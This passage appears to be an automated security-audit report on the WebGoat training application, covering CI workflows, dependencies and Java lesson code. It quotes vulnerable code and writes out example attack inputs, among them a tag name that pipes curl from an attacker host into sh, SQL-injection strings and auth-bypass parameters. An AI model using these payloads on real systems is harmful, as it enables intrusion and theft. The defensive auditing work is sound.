
## .github/workflows/build.yml

### [MEDIUM] Third-party actions referenced by mutable tags (supply-chain risk)
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-829
- **Evidence**:
```
            -   name: Checkout git repository
                uses: actions/checkout@v7
            -   name: Setup python
                uses: actions/setup-python@v7
            ...
            -   name: Pre-commit checks
                uses: pre-commit/action@v3.0.1
            -   name: pre-commit-c-lite
                uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: External actions are pinned to mutable Git tags (`@v7`, `@v3.0.1`, `@v1.2.0`) rather than immutable full-length commit SHAs. Tags can be force-moved by a compromised maintainer account or via a tag-takeover/repo-transfer, causing the pipeline to silently execute attacker-controlled code with access to the repository and any tokens available to the job. Pinning actions to a commit SHA (e.g. `actions/checkout@<full-sha>`) and/or using a tool like Dependabot/`step-security` hardening removes this trust boundary problem. Note also that `actions/checkout@v7` and `actions/setup-python@v7` do not correspond to published releases, which should be verified before trusting.

### [LOW] Workflow/jobs run without an explicit least-privilege `permissions` block
- **File**: `.github/workflows/build.yml:13`
- **CWE**: CWE-250
- **Evidence**:
```
jobs:
    pre-commit:
        name: Pre-commit check
        runs-on: ubuntu-latest
```
- **Explanation**: No top-level or job-level `permissions:` key is defined, so jobs inherit the repository's default `GITHUB_TOKEN` scope, which is frequently configured as read/write. This workflow triggers on `pull_request` and executes build/test code (`mvn verify`, pre-commit hooks) from untrusted contributions. If the default token grants write permissions, a malicious PR could abuse that token (e.g. pushing changes, modifying issues/PRs, or triggering further workflows) during the build. Adding an explicit restrictive block such as `permissions: contents: read` limits the blast radius.

## .github/workflows/release.yml

### [HIGH] Script injection via untrusted `github.ref_name` interpolated into shell `run` steps
- **File**: `.github/workflows/release.yml:23`
- **CWE**: CWE-94

- **Evidence**:
```
      - name: "Set labels for ${{ github.ref }}"
        run: |
          echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
          WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
          echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**:
The tag name that triggers this workflow is interpolated by the GitHub Actions expression engine *directly into the shell script body before the shell ever parses it*. Git ref names allow almost every character except space, `~`, `^`, `:`, `?`, `*`, `[`, `\` — notably `$`, `(`, `)`, `` ` ``, `;`, `|`, `&`, which means a tag such as

```
v1.0$(curl -s http://attacker/x.sh | sh)
```

is a valid ref and is expanded into the script as literal shell code. Pushing such a tag executes arbitrary commands on the runner **before** any of the intended steps run, with the runner environment and the job's permissions attached. Because this job runs on a tag push with `permissions: contents: write` and an `environment: release`, the injected code can read `GITHUB_TOKEN` (exfiltrating it to create/publish releases or contents), steal `DOCKERHUB_USERNAME`/`DOCKERHUB_TOKEN` (used later at lines 57–58) and push malicious images to `webgoat/webgoat`, and modify the repository. Even without `$()`, breaking out of the surrounding double quotes (`"`) allows injecting additional commands. Any account able to create/push a `v*` tag, or a compromised/maintainer-error tag push, becomes remote code execution in the release pipeline.

The same tainted expression is reused a second time in the Maven step, again unquoted:

```
      - name: "Build with Maven"
        run: |
          mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```

where `env.WEBGOAT_MAVEN_VERSION` holds the attacker-controlled substring of the tag, again giving unquoted shell word/command injection. Fix: never interpolate `${{ }}` into `run:`; pass it as data, e.g. `env: TAG: ${{ github.ref_name }}` and reference `"$TAG"` quoted inside the script, and validate the tag against a strict pattern (`[[ "$TAG" =~ ^v[0-9]+\.[0-9]+(\.[0-9]+)?$ ]]`) before use.

### [MEDIUM] Attacker-controlled tag name propagated into Docker image tags, build args and release asset path
- **File**: `.github/workflows/release.yml:41`
- **CWE**: CWE-20

- **Evidence**:
```
        files: |
          target/webgoat-${{ env.WEBGOAT_MAVEN_VERSION }}.jar
...
        tags: |
          webgoat/webgoat:${{ env.WEBGOAT_TAG_VERSION }}
          webgoat/webgoat:latest
        build-args: |
          webgoat_version=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**:
`WEBGOAT_TAG_VERSION` / `WEBGOAT_MAVEN_VERSION` are derived verbatim from `github.ref_name` (lines 25–27) and are then fed, without validation, into (a) a file glob/path for the GitHub release asset, (b) Docker image tags and (c) a Docker `build-arg` consumed by the `Dockerfile` (which will typically `ADD`/`COPY` that versioned jar and may `RUN`/`ENV` it). Because the value is unvalidated, a crafted tag can escape the intended `target/webgoat-<version>.jar` path (e.g. `../` segments where allowed, or extra whitespace/quote characters), or produce image tags that collide with / overwrite the `latest` and other legitimate tags on Docker Hub. Combined with the `push: true` and `webgoat/webgoat:latest` tag, this allows publishing a malicious image under a name downstream users pull, i.e. a supply-chain compromise of the published artifact. Validate the version against an allow-list regex and construct paths/tags from the sanitized value only.

### [LOW] Third-party actions referenced by mutable tags instead of pinned commit SHAs
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829

- **Evidence**:
```
      - name: "Create release"
        uses: softprops/action-gh-release@v3
```
- **Explanation**:
The workflow grants `contents: write`, `pull-requests: write`, and Docker Hub credentials to several third-party actions that are referenced only by mutable major-version tags (`softprops/action-gh-release@v3`, `docker/*`, `devops-infra/action-commit-push@v1.5.0`, `devops-infra/action-pull-request@v1.4.0`). A major-version tag can be moved by its upstream maintainers (or by an attacker who compromises their account), so malicious code can be pulled into this privileged release pipeline without any change to this file. Pin all `uses:` references to full commit SHAs (with a version comment) and/or use a hash-verifying action manager.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [CRITICAL] Insecure Deserialization via Vulnerable XStream Version
- **File**: `pom.xml:112`
- **CWE**: CWE-502
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
```
and the dependency actually placed on the classpath:
```
      <dependency>
        <groupId>com.thoughtworks.xstream</groupId>
        <artifactId>xstream</artifactId>
      </dependency>
```
(managed to `1.4.5` via `<dependencyManagement>` at lines 145–149)
- **Explanation**: XStream `1.4.5` predates the security framework introduced in 1.4.7+ and is affected by the long series of Remote-Code-Execution deserialization CVEs (e.g. CVE-2021-21344 … CVE-2021-39154 and the `java.util.PriorityQueue`/`EventListener`/`ProcessBuilder`/`ImageIO` converter gadgets). Because the library is pulled into the runtime classpath, any code path that feeds attacker-controlled XML into `XStream.fromXML(...)` (or `unmarshal`) allows an attacker to instantiate arbitrary converter-backed objects and execute OS commands on the host, leading to full application and server compromise. The version must be upgraded to a hardened, allow-listed release (≥ 1.4.21) with the default security framework enabled.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] OS Command Injection via deserialized task action
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-78
- **Evidence**:
```
    // condition is here to prevent you from destroying the goat altogether
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: `taskAction` is a `String` field of a `Serializable` object and is taken verbatim from attacker-controlled serialized input. During `readObject()` it is handed directly to `Runtime.getRuntime().exec(taskAction)`. Because `exec(String)` tokenizes the value into a command plus arguments, any object that can be pushed into the deserialization sink (session/cookie payload, cached object, file, HTTP body) causes an arbitrary process to be spawned on the server under the application's privileges. The only guards are a prefix blacklist (`sleep`/`ping`) and a 22-character length limit, both of which are trivially satisfied by attackers, e.g. `sleep 5` for a timing probe or a crafted `sleep`/`ping` command line that reads/writes files or exfiltrates data. Since the command runs inside `readObject`, exploitation happens before any authorization or validation logic can intervene, leading to full server compromise (RCE) and data disclosure (the command's stdout is also streamed into the application log).

### [HIGH] Insecure Deserialization gadget (code execution in readObject)
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
```
- **Explanation**: The class is `Serializable` with a fixed `serialVersionUID = 2` and a custom `readObject()` that performs privileged side effects (spawning a process) using fields restored from the stream. This makes every untrusted byte stream that can reach an `ObjectInputStream` for this type a remote-code-execution vector: the attacker controls `taskName`, `taskAction`, and `requestedExecutionTime`, and the "staleness" check only compares the supplied timestamp against the current time — an attacker simply sets `requestedExecutionTime` to `LocalDateTime.now()` in the serialized payload. Any deserialization entry point that accepts this type (HTTP session persistence, remember-me cookies, request body, cached queue) results in arbitrary command execution, as shown above.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

Analysis of the configuration shows standard, framework-provided security-relevant wiring:

- Template resolvers use fixed `classpath:` prefixes and Spring's `ResourceLoader`/`SpringResourceTemplateResolver`, which resolve against the classpath rather than an attacker-controlled filesystem path; template names come from lesson definitions, not request input.
- Static resource handlers (`/images/**`, `/lesson_js/**`, etc.) are registered with `ClassPathResource` locations, and Spring MVC's `PathResourceResolver` normalizes and rejects `../` traversal sequences.
- No user input reaches a shell, SQL, deserialization, or redirect sink here; `SessionLocaleResolver` + `LocaleChangeInterceptor` only affect the stored locale, and the `ObjectMapper` bean does not enable default typing or polymorphic deserialization.
- The `ObjectMapper` bean is a plain, safe configuration (pretty-printing + JSR-310 module), with no gadget-enabling features enabled.

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Plaintext password encoder (NoOpPasswordEncoder) used for all authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: Registering `NoOpPasswordEncoder` as the (only) password encoder means credentials are stored and compared in cleartext. Any read access to the user store (SQL injection in another lesson, a database backup/leak, a debug endpoint such as the exposed `/actuator/**` endpoints, or an admin export) immediately yields usable passwords for every account. Users also tend to reuse these passwords elsewhere, so the impact extends beyond this application. Passwords must be hashed with a adaptive, salted algorithm (BCrypt/Argon2/PBKDF2) instead.

### [HIGH] CSRF protection disabled globally while cookie/session authentication is enabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
        .csrf(csrf -> csrf.disable())
```
- **Explanation**: The chain authenticates users with a JSESSIONID cookie (`formLogin`, `oauth2Login`, `logout(...invalidateHttpSession)`) but turns CSRF protection off for the whole application, including state-changing form endpoints (login, registration, lesson actions, `POST /mail`). An attacker can host a page that submits an auto-submitting form (or performs a top-level POST) to any authenticated endpoint; because the browser automatically attaches the session cookie, the victim's actions are executed with their privileges (account changes, lesson/attack actions, sending mail, admin actions if the victim holds `WEBGOAT_ADMIN`). The `login` form is additionally vulnerable to login-CSRF, allowing an attacker to bind a victim to an attacker-controlled account. CSRF tokens (or SameSite cookies plus strict token checks for the remaining POST endpoints) should be enforced.

### [HIGH] Spring Boot actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```
                        "/plugins/**",
                        "/proxy.pac",
                        "/registration",
                        "/register.mvc",
                        "/actuator/**")
                    .permitAll()
```
- **Explanation**: Every actuator path is declared `permitAll()`, so unauthenticated remote users can reach whatever actuator endpoints are enabled by `management.endpoints.*`. Endpoints such as `/actuator/heapdump` leak the whole JVM heap (in-memory session tokens, credentials, DB connection strings, OAuth client secrets), `/actuator/env` and `/actuator/configprops` disclose configuration and secrets, `/actuator/logfile` discloses internal data, and `/actuator/shutdown`/`jolokia`-style endpoints allow state change. Even when individual endpoints are disabled by properties, this blanket rule guarantees any future/extra actuator endpoint (or a management-port exposure) is instantly public. Actuator paths should require an admin role and/or be bound to a separate, network-restricted management port.

### [MEDIUM] All browser security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
        .headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers block removes `X-Frame-Options`/`frame-ancestors` CSP, `X-Content-Type-Options: nosniff`, `Cache-Control`/`Pragma`, `Strict-Transport-Security`, and the browser XSS/filter protections. The absence of framing restrictions makes the whole application (including the authenticated admin area under `/service/admin/**`) embeddable in an attacker's iframe, enabling clickjacking/UI-redress attacks that trigger authenticated actions — especially effective here because CSRF tokens are also disabled. The missing `nosniff` and cache headers additionally allow content-sniffing XSS and caching of authenticated pages in shared/proxy caches.

### [LOW] Unauthenticated state-changing `POST /mail` endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306
- **Evidence**:
```
                      // Reading the mailbox (GET /mail) stays authenticated so users only see their own mail.
                      .requestMatchers(HttpMethod.POST, "/mail")
                      .permitAll()
```
- **Explanation**: The write side of the mail feature is publicly reachable by anyone with no session and no CSRF token. Any anonymous visitor can create mail records (e.g., addressing messages to arbitrary known user names), which allows mailbox flooding/denial of storage, and lets an attacker plant trusted-looking internal messages in another user's inbox for phishing/social engineering — content that the victim will later read through the authenticated `GET /mail` view. The lesson-local posting should be authenticated (or restricted by an internal-only network path/signed request) and rate-limited rather than globally permitted.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Missing authorization on `DELETE /mail` destroys every user's mailbox
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The handler never resolves the authenticated principal (unlike `mail()` and `count()`, which both scope by `authentication.getName()`) and instead calls `deleteAll()`, which wipes the shared mailbox table for **all** users. Any client that can reach this endpoint (including anonymous users, since the controller performs no access check of its own and `/mail` is a first-class UI route used by the navigation bar) can irreversibly destroy every stored email — including mail from lessons that other users are supposed to read. This is a missing function-level authorization / cross-user data destruction flaw: an attacker simply issues `DELETE /mail` and no user retains any mailbox content. The operation must be scoped, e.g. `mailboxRepository.deleteByRecipient(username)` with the username taken from `Authentication`.

### [MEDIUM] Unauthenticated, attacker-controlled `Email` deserialization allows recipient spoofing and record overwrite
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-915
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The whole `Email` entity is bound straight from the request body and persisted with `save()`. Two consequences:
  1. **Recipient/sender spoofing (mass assignment, CWE-915)**: `recipient` is fully attacker-controlled and never validated against the authenticated principal, so any client can inject mail into *another* user's mailbox (`{"recipient":"tomcat","subject":"...","body":"..."}`). Because the mailbox is the trusted channel through which lessons deliver instructions/tokens, a victim can be socially engineered with forged “system” mail (phishing, credential/token theft inside the app's trusted UI), and other users' unread counts/badges can be manipulated.
  2. **Object overwrite via `id`**: `save()` performs a merge when the entity carries an identifier, so posting a body containing an existing `id` overwrites an existing message belonging to another user instead of creating a new one — an integrity/IDOR style write to arbitrary mailbox records.

  The endpoint also has no `Authentication` parameter, so nothing prevents it from being exercised by unauthenticated callers if `/mail` is not separately denied in the security configuration. The fix is to bind only user-controllable fields into a DTO, force `recipient` (and any sender identity) from `Authentication`, and let the datastore generate the identifier.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [CRITICAL] SQL Injection via Username in DDL Statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
  private void createLessonsForUser(WebGoatUser webGoatUser) {
    jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
    flywayLessons.apply(webGoatUser.getUsername()).migrate();
  }
```
- **Explanation**: The username supplied by the attacker during registration/sign-up is concatenated directly into a SQL statement executed by `JdbcTemplate.execute()`. Although the value is wrapped in double quotes, the attacker controls the raw string and can terminate the identifier and inject arbitrary SQL, e.g. registering a username such as:

```
pwn" authorization dba; CREATE TABLE evil (s varchar); GRANT DBA TO pwn; --
```

Because `execute()` runs the whole string as a statement batch, any statement can be appended. The created schema is even executed `authorization dba`, so the injected statements run with elevated privileges, giving the attacker full read/write access to the embedded database (extracting all users/credentials, dropping data, or creating new admin objects). The same untrusted value is also passed to `flywayLessons.apply(...)`, which can be abused to point Flyway at attacker-chosen locations in some configurations.

### [MEDIUM] Passwords Stored and Accepted in Plaintext (No Password Hashing)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94`
- **CWE**: CWE-256
- **Evidence**:
```java
  public void resetPassword(String username, String newPassword) {
    WebGoatUser existing = userRepository.findByUsername(username);
    if (existing == null) {
      throw new UsernameNotFoundException("User not found: " + username);
    }
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
  }
```
- **Explanation**: The password is persisted verbatim (the Javadoc explicitly confirms the application authenticates with `NoOpPasswordEncoder`), both here and in `addUser()`/`WebGoatUser` construction. Any disclosure of the datastore — SQL injection as above, a database/backup leak, or read access to the mailbox/users table — instantly yields every user's cleartext credential, which users typically reuse elsewhere. Passwords must be hashed with a slow KDF (BCrypt/Argon2/PBKDF2) before being saved.

### [LOW] Username Enumeration in Authentication/Reset Error Messages
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:97`
- **CWE**: CWE-204
- **Evidence**:
```java
      throw new UsernameNotFoundException("User not found: " + username);
```
- **Explanation**: `resetPassword()` distinguishes "user exists" from "user does not exist" by echoing the supplied username back in the exception, which is normally surfaced through the API/response. An attacker can therefore enumerate valid account names (useful for credential-stuffing or targeted brute force) and, since the raw input is echoed, any view that renders this message without escaping can also become an injection/XSS sink. Use a generic, non-differentiating error message.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [CRITICAL] Authentication Bypass via Missing Security-Question Keys
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287
- **Evidence**:
```java
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
  }
```
- **Explanation**: The verification only rejects an answer when the key is present *and* wrong; a missing key is silently treated as satisfied. The only other check is that the map has exactly the same number of entries as the store (2). An attacker who has no knowledge of the secret answers can therefore POST any two arbitrary parameter names, e.g. `secQuestion0=a&secQuestion99=b` (or `foo=1&bar=2`). Neither `containsKey` guard fires, the size check passes, and the method returns `true`. This grants full authentication bypass on the account-recovery/verification flow with a single request — no secrets needed.

### [HIGH] Verification Ignores the Requested User ID (Broken Access Control / IDOR)
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:59`
- **CWE**: CWE-863
- **Evidence**:
```java
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    ...
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    ...
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
```
- **Explanation**: The `userId` supplied by the caller is never used for the lookup. The code always reads the hard-coded `verifyUserId` (1223445) record from `secQuestionStore`, even though the store is a map keyed by user id and is clearly intended to be indexed (`secQuestionStore.get(<id>)`). Consequently the verification routine can be driven for *any* account: an attacker targeting user X (or a privileged/admin account) obtains a successful "verified" result that is evaluated against a completely different account's secrets. Any downstream logic that trusts `verifyAccount(userId, ...)` to authorize a password reset / account takeover for `userId` is thus fully bypassed — an unauthenticated attacker can take over arbitrary accounts.

### [MEDIUM] Hard-coded Security-Question Answers for Account Verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:17`
- **CWE**: CWE-798
- **Evidence**:
```java
  static {
    userSecQuestions.put("secQuestion0", "Dr. Watson");
    userSecQuestions.put("secQuestion1", "Baker Street");
  }
```
- **Explanation**: The second-factor secrets that protect the account-verification flow are embedded as literal constants in the source (and therefore in the compiled artifact / repository). Anyone with read access to the code, or who can extract them from the deployed WAR (decompilation, source disclosure, leaked repository), instantly knows the answers for user `1223445` and can complete the verification legitimately, bypassing the intent of the knowledge factor. Secrets used for authentication must be stored in external, access-controlled configuration/credential stores and, for answers to user-chosen questions, as salted hashes rather than plaintext constants.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [CRITICAL] SQL Injection in login query via string concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43`
- **CWE**: CWE-89
- **Evidence**:
```java
  try (var connection = dataSource.getConnection()) {
    PreparedStatement statement =
        connection.prepareStatement(
            "select password from challenge_users where userid = '"
                + username_login
                + "' and password = '"
                + password_login
                + "'");
    ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Both `username_login` and `password_login` come straight from user-controlled request parameters and are concatenated into the SQL string before the statement is prepared. Using `PreparedStatement` here provides no protection because no bind parameters (`?`) are used and no escaping is performed, so the attacker fully controls the generated query. Although line 39 forces the username to be `Larry`, the attacker only needs to supply `Larry` as the username and inject through `password_login`, e.g. `' OR '1'='1` producing `... where userid = 'Larry' and password = '' OR '1'='1'`, or `Larry' -- ` to truncate the password check. `resultSet.next()` then returns true and the endpoint hands back the solved-challenge response including the flag (`flags.getFlag(5)`), bypassing authentication entirely. Depending on the JDBC driver/permissions, further payloads (`UNION SELECT`, stacked statements on some drivers) can exfiltrate or modify data in the backing database, exposing credentials of other users and the underlying data store. The fix is to parameterize the query (`where userid = ? and password = ?` with `setString`) and to verify the password with a constant-time hash comparison (e.g. BCrypt) instead of matching a stored plaintext password.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA keys generated with an insecurely small public exponent (e = 3)

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-326
- **Evidence**:
```
  public static KeyPair generateKeyPair()
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {
    KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
    RSAKeyGenParameterSpec kpgSpec =
        new RSAKeyGenParameterSpec(
            2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
    keyPairGenerator.initialize(kpgSpec);
    // keyPairGenerator.initialize(2048);
    return keyPairGenerator.generateKeyPair();
  }
```
with

```
  private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
  };
```

- **Explanation**: Every key produced by this utility (and therefore every key handed out / validated by the crypto lessons that use `CryptoUtil`) is generated with a public exponent chosen uniformly at random from `{3, 5, 17, 257, 65537}`, i.e. ~40% of the keys use one of the dangerously small exponents 3 or 5. The 2048-bit modulus length gives no protection here — the security of the key pair depends on `e`. With `e = 3` and PKCS#1 v1.5 padding (which is exactly what `Signature.getInstance("SHA256withRSA")` at line 67/96 uses), the schemes are vulnerable to:
  * Bleichenbacher's low-exponent adaptive chosen-message signature forgery (forgeable signatures when the attacker can influence/obtain a single signing of a related value), and
  * the cube-root / Håstad broadcast and Coppersmith short-padding attacks against RSA encryption with low-entropy padded plaintexts.
  An attacker interacting with any feature that signs or encrypts with such a generated key can therefore forge signatures or recover plaintexts, defeating the confidentiality/integrity guarantee the code claims to provide. The fix is to drop the `RSAKeyGenParameterSpec` exponent selection (use `keyPairGenerator.initialize(2048)`, which yields `e = 65537`) and never allow exponents below 2^16.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of cryptographically broken MD5 digest for secret/password hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
    MessageDigest md = MessageDigest.getInstance("MD5");
    md.update(secret.getBytes());
    byte[] digest = md.digest();
    md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
    request.getSession().setAttribute("md5Hash", md5Hash);
```
- **Explanation**: The endpoint `/crypto/hashing/md5` publishes the raw MD5 digest of a server-side secret to any client, and the same digest is the only barrier protecting the value stored in the session (`md5Secret`) that is later used as an answer in `completed()`. MD5 is collision-broken and, more importantly for this flow, is an unsalted, single-round hash of a value drawn from a five-entry dictionary (line 28). An attacker simply looks the returned hex digest up in a rainbow table or brute-forces the handful of candidate strings offline in microseconds, recovers the plaintext secret, and submits it as `answer_pwd1` to `/crypto/hashing` — bypassing the intended protection of the server-side secret. The same pattern is reused in `getHash()` (line 83), which would let a caller request any weak algorithm (e.g. MD5, SHA-1) if it is ever driven by attacker-controlled input.

### [MEDIUM] Predictable secret selection using non-cryptographic PRNG (`java.util.Random`)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
    String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a 48-bit LCG that is fully recoverable from a small number of observed outputs; it must never be used to select security-relevant values. Here it picks the "secret" that is later treated as a shared answer in `completed()`, and a fresh instance is created per request (line 55 does the same for the SHA-256 path). Because the seed is derived from `System.nanoTime()`, an attacker who can correlate a few session responses (or who simply observes the returned digests, which map 1:1 to the candidate array) can confirm/predict which index is being drawn and therefore which "secret" will be used, removing all entropy from the value. Combined with the hard-coded candidate list, the effective secret is fully predictable rather than random.

### [MEDIUM] Hard-coded secret values used as the assignment credential
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The "secret" that protects the server-side session state (`md5Secret` / `sha256Secret`) and that must be supplied to `POST /crypto/hashing` to be considered valid is chosen exclusively from a fixed, public five-element list compiled into the class. An attacker does not need to break the hash at all: they can just submit each of the five candidates (plus trivial mutations) as `answer_pwd1`/`answer_pwd2` and the `equals` comparison at line 74 will succeed. This is a hard-coded credential — the entire protection relies on a value that is known in advance to anyone with access to the source or who guesses a common weak password, and it also enables unthrottled offline/online guessing since the candidate space is five items.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [LOW] Log injection via unvalidated user input in log statement
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:66`
- **CWE**: CWE-117
- **Evidence**:
```java
    if (!DatatypeConverter.printHexBinary(rsaPubKey.getModulus().toByteArray())
        .equals(tempModulus.toUpperCase())) {
      log.warn("modulus {} incorrect", modulus);
      return failed(this).feedback("crypto-signing.modulusnotok").build();
    }
```
- **Explanation**: The `modulus` request parameter is taken verbatim from an unauthenticated attacker-controlled `@RequestParam` and written straight into the log with `log.warn("modulus {} incorrect", modulus)`. No length limit, character whitelist, or CR/LF stripping is applied before the parameter is validated. An attacker can send a modulus containing CRLF sequences (e.g. `modulus=%0A2024-01-01%20INFO%20[Security] admin logged in from ...`) or ANSI terminal escapes and have arbitrary forged lines, fake log entries, or control characters injected into the application/server log. Depending on the log sink this enables log/audit-trail forgery to hide other attacks, misleading SIEM correlation and incident response, terminal escape injection when logs are tailed in a client, and unbounded memory/disk consumption when very large parameter values are logged (log-flooding DoS). The fix is to validate/normalize the parameter (hex-only, bounded length) or sanitize newlines before logging.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Unsafe deserialization of user-supplied data leads to remote code execution
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
  @PostMapping("/InsecureDeserialization/task")
  @ResponseBody
  public AttackResult completed(@RequestParam String token) throws IOException {
    String b64token;
    long before;
    long after;
    int delay;

    b64token = token.replace('-', '+').replace('_', '/');

    try (ObjectInputStream ois =
        new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
      before = System.currentTimeMillis();
      Object o = ois.readObject();
```
- **Explanation**: The `/InsecureDeserialization/task` endpoint takes an arbitrary, attacker-controlled `token` request parameter, Base64-decodes it and feeds the raw bytes straight into `ObjectInputStream.readObject()`. No `ObjectInputFilter`, allow/deny list, or class validation is applied *before* object construction, and the `instanceof VulnerableTaskHolder` check on line 46 happens **after** the payload has already been fully materialized by `readObject()`. An attacker can therefore build a serialized object graph using any gadget chain present on the classpath (Commons-Collections, Spring, Groovy, Jackson, JDK-internal chains, etc.) and POST it to this endpoint. During deserialization the attacker-controlled `readObject`/`hashCode`/`equals`/setter/factory methods are invoked, giving arbitrary code execution in the JVM (web shell, credential theft, lateral movement), or denial of service via resource-exhaustion/`hashCode` bomb payloads. Because the value is URL/Base64 transferable, this is trivially reachable through a single HTTP request (and, given no per-object validation, also usable for SSRF-style connection attacks embedded in gadget chains). Remediation: never deserialize untrusted bytes; if unavoidable, apply a strict `ObjectInputFilter` (`setInputFilter` / `jdk.serialFilter`) allowing only the exact expected classes, and 